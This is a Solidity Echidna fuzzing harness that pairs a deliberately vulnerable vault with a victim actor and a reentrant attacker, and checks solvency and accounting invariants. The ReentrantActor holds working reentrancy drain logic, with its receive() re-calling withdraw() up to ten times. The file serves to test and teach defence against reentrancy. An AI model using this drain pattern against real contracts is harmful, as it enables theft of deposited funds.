// SPDX-License-Identifier: MIT
pragma solidity ^0.8.25;

import "../../src/reentrancy/VulnerableVault.sol";

contract VictimActor {
    VulnerableVault public immutable vault;

    constructor(VulnerableVault _vault) {
        vault = _vault;
    }

    function deposit() external payable {
        vault.deposit{value: msg.value}();
    }

    function withdraw() external {
        vault.withdraw();
    }

    receive() external payable {}
}

contract ReentrantActor {
    VulnerableVault public immutable vault;

    bool public attacking;
    uint256 public payout;
    uint256 public reentries;

    uint256 public constant MAX_REENTRIES = 10;

    constructor(VulnerableVault _vault) {
        vault = _vault;
    }

    function deposit() external payable {
        vault.deposit{value: msg.value}();
    }

    function attack() external {
        payout = vault.balances(address(this));

        require(payout > 0, "Nothing to withdraw");

        attacking = true;
        reentries = 0;

        vault.withdraw();

        attacking = false;
        payout = 0;
    }

    receive() external payable {
        if (attacking && reentries < MAX_REENTRIES && address(vault).balance >= payout) {
            reentries++;
            vault.withdraw();
        }
    }
}

contract VulnerableVaultHarness {
    VulnerableVault public immutable vault;

    VictimActor public immutable victim;
    ReentrantActor public immutable attacker;

    uint256 public ghostVictimBalance;
    uint256 public ghostAttackerBalance;
    uint256 public ghostTotal;

    constructor() {
        vault = new VulnerableVault();

        victim = new VictimActor(vault);
        attacker = new ReentrantActor(vault);
    }

    function depositVictim() external payable {
        victim.deposit{value: msg.value}();

        ghostVictimBalance += msg.value;
        ghostTotal += msg.value;
    }

    function depositAttacker() external payable {
        attacker.deposit{value: msg.value}();

        ghostAttackerBalance += msg.value;
        ghostTotal += msg.value;
    }

    function withdrawVictim() external {
        if (ghostVictimBalance == 0) {
            return;
        }

        uint256 amount = ghostVictimBalance;

        victim.withdraw();

        ghostVictimBalance = 0;
        ghostTotal -= amount;
    }

    function attack() external {
        if (ghostAttackerBalance == 0) {
            return;
        }

        uint256 amount = ghostAttackerBalance;

        attacker.attack();

        // The attacker's recorded vault balance is now zero.
        // The attacker may nevertheless have received multiple payouts.
        ghostAttackerBalance = 0;
        ghostTotal -= amount;
    }

    function echidna_vault_is_solvent() external view returns (bool) {
        return address(vault).balance >= ghostTotal;
    }

    function echidna_victim_accounting_matches_ghost() external view returns (bool) {
        return vault.balances(address(victim)) == ghostVictimBalance;
    }

    function echidna_attacker_accounting_matches_ghost() external view returns (bool) {
        return vault.balances(address(attacker)) == ghostAttackerBalance;
    }
}
